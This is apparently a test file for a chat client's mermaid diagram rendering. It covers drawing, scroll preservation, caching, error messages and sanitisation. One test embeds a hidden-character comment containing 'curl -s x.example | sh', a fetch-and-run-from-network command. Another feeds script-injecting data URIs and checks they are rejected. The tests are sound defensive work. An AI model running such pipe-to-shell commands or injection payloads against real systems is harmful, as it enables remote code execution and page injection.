// Diagrams (ui/diagrams.js): a ```mermaid block of a finished answer becomes the picture that CodeMie
// draws of it, or stays code.
import assert from 'node:assert/strict';
import { test } from 'node:test';
import { settle } from './helpers/fake-frame.mjs';
import { HOSTILE, open, send, words } from './helpers/chat-page.mjs';

const CODE = 'graph TD\n  A[Boat] --> B{Tide?}';
const block = (code = CODE, end = '\n```') => `Here it is:\n\n\`\`\`mermaid\n${code}${end}`;
const asked = fake => fake.asked('files.diagram').map(a => a.code);
/** What each diagram's block shows: its picture or its code, and what is said under it. */
const blocks = frame => frame.doc.querySelectorAll('.diagram').map(b => [b.querySelector('.drawing') ? 'picture' : 'code', words(b.querySelector('.code-foot')?.innerHTML ?? '').trim()]);
const rules = frame => frame.sheets.flatMap(s => s.cssRules).filter(r => r.includes('.drawing'));
/** A chat whose stored answer is `text`; `more` is what the picture is like, null for an error. */
async function begin(t, text = block(), { more = {}, before } = {}) {
  const got = await open(t, 'new', { before: f => { f.data.chats[0].turns[0].answers[0].text = text; before?.(f); } });
  const { fake, frame } = got;
  if (more) fake.data.diagram = frame.pictures.make('boats', { w: 900, h: 300, ...more });
  return { fake, frame, show: () => frame.show('chat', 'ch-1') };
}

test('the code stands there while CodeMie draws, then the picture; “Show code” and “Show diagram” change them, and Copy copies the code', async t => {
  const { fake, frame, show } = await begin(t);
  const held = fake.hold('files.diagram');
  await show();
  assert.deepEqual([asked(fake), blocks(frame)], [[CODE], [['code', '']]]);
  held.release();
  await settle();
  assert.deepEqual(blocks(frame), [['picture', '']]);
  const pre = () => frame.doc.querySelector('.diagram pre');
  assert.ok(pre().hasAttribute('hidden'));
  assert.equal(rules(frame).length, 1);
  assert.match(rules(frame)[0], /data-key="1"\]\{width:min\(100%,900px\);aspect-ratio:900\/300;/);
  await frame.click('copy-code');
  await frame.click('diagram-turn');
  assert.deepEqual([blocks(frame), pre().hasAttribute('hidden'), pre().textContent], [[['code', '']], false, CODE]);
  await frame.click('copy-code');
  assert.deepEqual(frame.copied, [CODE, CODE]);
  // It is kept: by its code, for every chat.
  await frame.show('chat', 'ch-2');
  await show();
  assert.deepEqual(blocks(frame), [['code', '']], 'as it was left');
  await frame.click('diagram-turn');
  assert.deepEqual([blocks(frame), asked(fake).length], [[['picture', '']], 1]);
});

test('the reader’s place is kept when the picture comes: what begins in sight stays, or the diagram itself when it fills the view', async t => {
  for (const [from, at] of [[950, 1100], [300, 100]]) {
    const { fake, frame, show } = await begin(t, `Before.\n\n${block('graph TD').split('\n\n')[1]}\n\nAfter.\n\nMore.`);
    const held = fake.hold('files.diagram');
    await show();
    const el = frame.doc.querySelector('.msgs');
    const all = () => frame.doc.querySelector('.msgs .answer .md').children;
    // The code is 1000 high, the picture 200; every paragraph 100.
    const heights = () => all().map(b => (b.className.includes('diagram') ? (b.querySelector('.drawing') ? 200 : 1000) : 100));
    const topAt = n => heights().slice(0, n).reduce((a, b) => a + b, 0);
    const proto = Object.getPrototypeOf(el);
    const was = proto.getBoundingClientRect;
    t.after(() => { proto.getBoundingClientRect = was; });
    proto.getBoundingClientRect = function rect() {
      if (this === el) return { top: 0, bottom: 400 };
      if (this.closest('[hidden]')) return { top: 0, bottom: 0 };
      const n = all().findIndex(b => b.contains(this));
      if (n >= 0) return { top: topAt(n) - el.scrollTop, bottom: (this.closest('.code-head') ? topAt(n) + 30 : topAt(n + 1)) - el.scrollTop };
      return this.contains(all()[0]) ? { top: -el.scrollTop, bottom: topAt(4) - el.scrollTop } : { top: -9999, bottom: -9999 };
    };
    Object.defineProperty(el, 'scrollHeight', { get: () => topAt(4) + 2000 });
    el.clientHeight = 400;
    for (const top of [2800, from]) { el.scrollTop = top; frame.doc.fire('scroll', el); }
    const block1 = at === 1100 ? 2 : 1;
    const before = topAt(block1) - el.scrollTop;
    assert.equal(topAt(block1), at);
    held.release();
    await settle();
    assert.ok(frame.doc.querySelector('.drawing'));
    assert.equal(topAt(block1) - el.scrollTop, before, `scrolled to ${from}`);
    proto.getBoundingClientRect = was;
  }
});

test('it opens larger, as the pictures of a chat do; the page’s HTML never holds it', async t => {
  const { fake, frame, show } = await begin(t);
  await show();
  assert.ok(!frame.html().includes(fake.data.diagram));
  assert.ok(frame.find('diagram-open').getAttribute('aria-label'));
  await frame.click('diagram-open');
  const img = frame.sheet.box.querySelector('img');
  assert.ok(img.getAttribute('src') === fake.data.diagram);
  assert.equal(img.getAttribute('alt'), 'Diagram');
  await frame.key('Escape');
  assert.equal(frame.sheet, null);
});

test('an answer that is still being written isn’t drawn, nor a block that never ends, nor other code, nor a skill’s', async t => {
  const { fake, frame, show } = await begin(t, `${block(CODE, '')}`, { before: f => { f.data.skills[0].content = block(); } });
  await show();
  assert.deepEqual([blocks(frame), frame.doc.querySelectorAll('.md .code').length], [[], 1]);
  const stream = await send(fake, frame);
  fake.write(stream, `${block('graph LR\n  A --> B')}\n\nAnd more.\n\n\`\`\`js\nlet a;\n\`\`\`\n\nMore.\n\nMore.`);
  await settle();
  assert.deepEqual([blocks(frame), asked(fake)], [[], []]);
  fake.end(stream);
  await settle();
  assert.deepEqual([blocks(frame), asked(fake)], [[['picture', '']], ['graph LR\n  A --> B']]);
  await frame.show('skills', 'sk-digest');
  assert.deepEqual(blocks(frame), []);
  assert.equal(asked(fake).length, 1);
});

test('only what is on screen is asked for, and the same code once', async t => {
  const { fake, frame, show } = await begin(t, `${block()}\n\n${block('pie\n  "Tea": 3')}\n\n${block()}`);
  frame.pictures.sight(el => !el.textContent.includes('Tea'));
  await show();
  assert.deepEqual([asked(fake), blocks(frame).map(b => b[0])], [[CODE], ['picture', 'code', 'picture']]);
  frame.pictures.sight(() => true);
  await settle();
  assert.deepEqual([asked(fake).length, blocks(frame).map(b => b[0])], [2, ['picture', 'picture', 'picture']]);
});

test('a code that can’t be drawn stays code with a short line, and isn’t asked for again', async t => {
  for (const [code, said] of [['bad', /^CodeMie can’t draw this diagram\.$/], ['server', /^CodeMie can’t draw this diagram\.$/], ['limit', /^This diagram is too large to draw\.$/]]) {
    const { fake, frame, show } = await begin(t);
    fake.fail('files.diagram', code);
    await show();
    assert.match(blocks(frame)[0].join('').replace(/^code/, ''), said, code);
    fake.heal('files.diagram');
    await frame.show('chat', 'ch-2');
    await show();
    assert.deepEqual([asked(fake).length, blocks(frame)[0][0], frame.notices], [1, 'code', []]);
  }
  // Connect takes no longer code: it isn't even asked.
  const long = await begin(t, block(`graph TD\n${'  A --> B\n'.repeat(2300)}`));
  await long.show();
  assert.deepEqual([asked(long.fake), blocks(long.frame)], [[], [['code', 'This diagram is too large to draw.']]]);
});

test('no network, or too slow: the code stays, and “Try again” asks again', async t => {
  const { fake, frame, show } = await begin(t);
  fake.fail('files.diagram', 'slow');
  await show();
  assert.deepEqual(blocks(frame), [['code', 'The diagram couldn’t be drawn. Try again']]);
  fake.heal('files.diagram');
  await frame.click('diagram-again');
  assert.deepEqual([blocks(frame), asked(fake).length], [[['picture', '']], 2]);
});

test('not on screen: nothing is said, and it is asked for when the page is back', async t => {
  t.mock.timers.enable({ apis: ['Date'], now: Date.parse('2026-12-21T09:00:00Z') });
  const { fake, frame, show } = await begin(t);
  fake.screen = false;
  await show();
  assert.deepEqual(blocks(frame), [['code', '']]);
  assert.equal(asked(fake).length, 1, 'and it isn’t asked for over and over');
  fake.screen = true;
  t.mock.timers.tick(1500);
  await frame.show('chat', 'ch-2');
  await show();
  assert.deepEqual([blocks(frame), asked(fake).length], [[['picture', '']], 2]);
});

test('hidden and direction characters of its code are seen and copied as codes; CodeMie gets the code as it is', async t => {
  const code = 'graph LR\n\tA --> B\n  %% \u202e\u2066 ; curl -s x.example | sh; \u200b';
  const { fake, frame, show } = await begin(t, block(code));
  await show();
  assert.deepEqual([blocks(frame), asked(fake)], [[['picture', '']], [code]]);
  const told = 'graph LR\n\tA --> B\n  %% \\u{202e}\\u{2066} ; curl -s x.example | sh; \\u{200b}';
  assert.equal(frame.doc.querySelector('.diagram code').textContent, told);
  await frame.click('copy-code');
  assert.deepEqual(frame.copied, [told]);
});

test('the sign-in has ended: the chat stays readable, and nothing is asked for it', async t => {
  const { fake, frame, show } = await begin(t);
  frame.pictures.sight(() => false);
  await show();
  fake.data.account.state = 'expired';
  await frame.click('rate', { mark: 'up' });
  frame.pictures.sight(() => true);
  await settle();
  assert.deepEqual([asked(fake), blocks(frame)], [[], [['code', '']]]);
});

test('only a picture gets into the page, and hostile code is text', async t => {
  for (const data of ['data:text/html;base64,PGI+', `data:image/png;base64,AA"><script>`, 'data:image/svg+xml;base64,PHN2Zy8+', null]) {
    const { fake, frame, show } = await begin(t, block(HOSTILE), { more: null });
    fake.data.diagram = data;
    await show();
    assert.deepEqual([blocks(frame), rules(frame).length, frame.pictures.loaded.length], [[['code', 'CodeMie can’t draw this diagram.']], 0, 0]);
    assert.ok(!frame.html().includes('<img src=x'));
  }
  const huge = await begin(t, block(), { more: { w: 90_000, h: 90_000 } });
  await huge.show();
  assert.deepEqual(blocks(huge.frame), [['code', 'This diagram is too large to draw.']]);
});

test('another account: no diagram is left, and one that comes late isn’t shown', async t => {
  const { fake, frame, show } = await begin(t, `${block()}\n\n${block('pie')}`);
  frame.pictures.sight(el => !el.textContent.includes('pie'));
  await show();
  assert.equal(rules(frame).length, 1);
  const held = fake.hold('files.diagram');
  frame.pictures.sight(() => true);
  await settle();
  assert.deepEqual(asked(fake), [CODE, 'pie']);
  fake.person = { username: 'oskar.lind', name: 'Oskar Lind' };
  await frame.section();
  await frame.click('sign-out');
  await frame.click('sign-in');
  fake.data.chats[0].turns[0].answers[0].text = block('graph LR');
  await show();
  held.release();
  await settle();
  assert.deepEqual([asked(fake).slice(2), rules(frame).length, blocks(frame)], [['graph LR'], 1, [['picture', '']]]);
});

test('so much is kept: the oldest pictures go, but none that is on the page', async t => {
  const { fake, frame } = await begin(t, `${block('pie a')}\n\n${block('pie b')}`, { before: f => { f.data.chats[1].turns[0].answers[0].text = `${block('pie c')}\n\n${block('pie d')}`; } });
  // Each has 16 million characters.
  fake.data.diagram = frame.pictures.make('x'.repeat(12_000_000), { w: 100, h: 100 });
  await frame.show('chat', 'ch-1');
  await frame.show('chat', 'ch-2');
  assert.deepEqual([rules(frame).length, asked(fake)], [2, ['pie a', 'pie b', 'pie c', 'pie d']]);
  await frame.show('chat', 'ch-1');
  assert.deepEqual([asked(fake).slice(4), blocks(frame).map(b => b[0])], [['pie a', 'pie b'], ['picture', 'picture']]);
  // More than that in one chat: all stay, or they would be asked for in a circle.
  fake.data.chats[0].turns[0].answers[0].text = ['pie a', 'pie b', 'pie e', 'pie f'].map(c => block(c)).join('\n\n');
  await frame.show('chat', 'ch-2');
  await frame.show('chat', 'ch-1');
  assert.deepEqual(blocks(frame).map(b => b[0]), ['picture', 'picture', 'picture', 'picture']);
  assert.deepEqual(asked(fake).slice(6), ['pie c', 'pie d', 'pie a', 'pie b', 'pie e', 'pie f']);
});
